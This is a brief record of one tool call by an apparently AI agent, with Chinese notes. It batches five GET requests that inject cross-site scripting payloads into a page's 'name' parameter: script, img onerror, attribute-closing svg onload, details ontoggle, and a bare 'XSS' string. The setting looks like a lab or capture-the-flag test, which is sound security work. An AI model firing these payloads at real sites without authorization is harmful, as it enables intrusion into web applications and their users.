# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 批量测试HTML标签注入payload验证浏览器执行路径

## Params

```json
{"@action":"tool_compose","human_readable_thought":"批量测试HTML标签注入payload验证浏览器执行路径","identifier":"batch_html_tag_payloads","next_movements":[{"content":"测试HTML标签注入payload集合","id":"try_html_injection_family","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"test_script_tag\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=\u003cscript\u003ealert(String.fromCharCode(88,83,83))\u003c/script\u003e 测试script标签是否被过滤\",\"depends_on\":[]},{\"call_id\":\"test_img_onerror\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=\u003cimg src=x onerror=alert(String.fromCharCode(88,83,83))\u003e 测试img标签注入\",\"depends_on\":[]},{\"call_id\":\"test_svg_onload\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=\"\u003e\u003csvg/onload=alert(String.fromCharCode(88,83,83))\u003e 闭合属性注入SVG\",\"depends_on\":[]},{\"call_id\":\"test_details_toggle\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=\u003cdetails/open/ontoggle=alert(String.fromCharCode(88,83,83))\u003e 测试ontoggle事件\",\"depends_on\":[]},{\"call_id\":\"test_bare_xss\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=XSS 提交裸XSS字符串观察是否通过验证\",\"depends_on\":[]}]"}
```

